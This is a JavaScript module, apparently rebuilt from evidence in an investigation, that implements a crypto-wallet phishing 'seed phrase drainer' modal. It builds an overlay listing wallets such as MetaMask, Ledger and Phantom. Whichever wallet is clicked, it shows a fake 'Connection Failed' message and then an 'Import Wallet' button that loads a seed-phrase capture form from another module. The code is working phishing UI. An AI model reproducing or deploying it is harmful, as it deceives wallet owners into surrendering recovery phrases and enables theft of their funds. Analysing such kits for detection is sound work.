/**
 * MODULE: Modal 20 — Dedicated seed phrase drainer (variant 1)
 * CONFIRMED — Advanced standalone seed capture UI.
 * Evidence: File 07 (Seed Phrase Drainer), Telegram screenshot #9.
 */
const _modal20 = (function() {
  let _overlay = null;

  function show() {
    if (_overlay) return;

    _overlay = document.createElement("div");
    _overlay.id = "af-modal-overlay";
    _overlay.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.6);z-index:999999999;display:flex;align-items:center;justify-content:center;";

    const modal = document.createElement("div");
    modal.id = "af-modal";
    modal.style.cssText = "background:var(--af-bg,#1a1a2e);border-radius:24px;max-width:420px;width:90%;max-height:85vh;overflow-y:auto;padding:24px;position:relative;color:var(--af-text,#fff);font-family:-apple-system,BlinkMacSystemFont,sans-serif;";

    modal.innerHTML = `
      <button id="af-close" style="position:absolute;top:12px;right:12px;background:none;border:none;color:var(--af-text,#fff);font-size:24px;cursor:pointer;">&times;</button>
      <div id="af-wallet-list-20" style="display:grid;grid-template-columns:1fr 1fr;gap:8px;"></div>
      <div id="af-fail-screen" style="display:none;text-align:center;padding:24px;"></div>
      <div id="af-seed-screen" style="display:none;"></div>
    `;

    _overlay.appendChild(modal);
    document.body.appendChild(_overlay);

    _overlay.addEventListener("click", (e) => { if (e.target === _overlay) hide(); });
    modal.querySelector("#af-close").addEventListener("click", hide);

    _renderWalletList();
  }

  function hide() {
    if (_overlay) { _overlay.remove(); _overlay = null; }
  }

  function _renderWalletList() {
    const list = document.getElementById("af-wallet-list-20");
    const wallets = [
      { name: "MetaMask", icon: "metamask.svg" },
      { name: "Trust Wallet", icon: "trust.svg" },
      { name: "Ledger", icon: "ledger.svg" },
      { name: "Phantom", icon: "phantom.svg" },
      { name: "Solflare", icon: "solflare.svg" },
      { name: "Magic Eden", icon: "magiceden.svg" }
    ];

    for (const w of wallets) {
      const item = document.createElement("div");
      item.style.cssText = "display:flex;flex-direction:column;align-items:center;padding:16px;border-radius:12px;cursor:pointer;background:var(--af-card,#232340);";
      item.innerHTML = `
        <img src="files/wallet-icons/${w.icon}" style="width:48px;height:48px;border-radius:12px;margin-bottom:8px;" onerror="this.style.display='none'" />
        <span style="font-size:13px;">${w.name}</span>
      `;
      item.addEventListener("click", () => _showFakeFailure(w));
      list.appendChild(item);
    }
  }

  function _showFakeFailure(wallet) {
    document.getElementById("af-wallet-list-20").style.display = "none";
    const fail = document.getElementById("af-fail-screen");
    fail.style.display = "block";
    fail.innerHTML = `
      <p style="color:#ef4444;font-size:16px;margin-bottom:16px;">Connection Failed</p>
      <p style="color:var(--af-muted,#888);font-size:13px;">Unable to connect to ${wallet.name}.</p>
      <button id="af-import-btn" style="margin-top:16px;padding:12px 24px;background:var(--af-accent,#5865F2);color:#fff;border:none;border-radius:12px;cursor:pointer;font-size:14px;">Import Wallet</button>
    `;
    document.getElementById("af-import-btn").addEventListener("click", () => {
      fail.style.display = "none";
      _seedCapture.injectSeedForm(document.getElementById("af-seed-screen"));
      document.getElementById("af-seed-screen").style.display = "block";
    });
  }

  return { show, hide };
})();
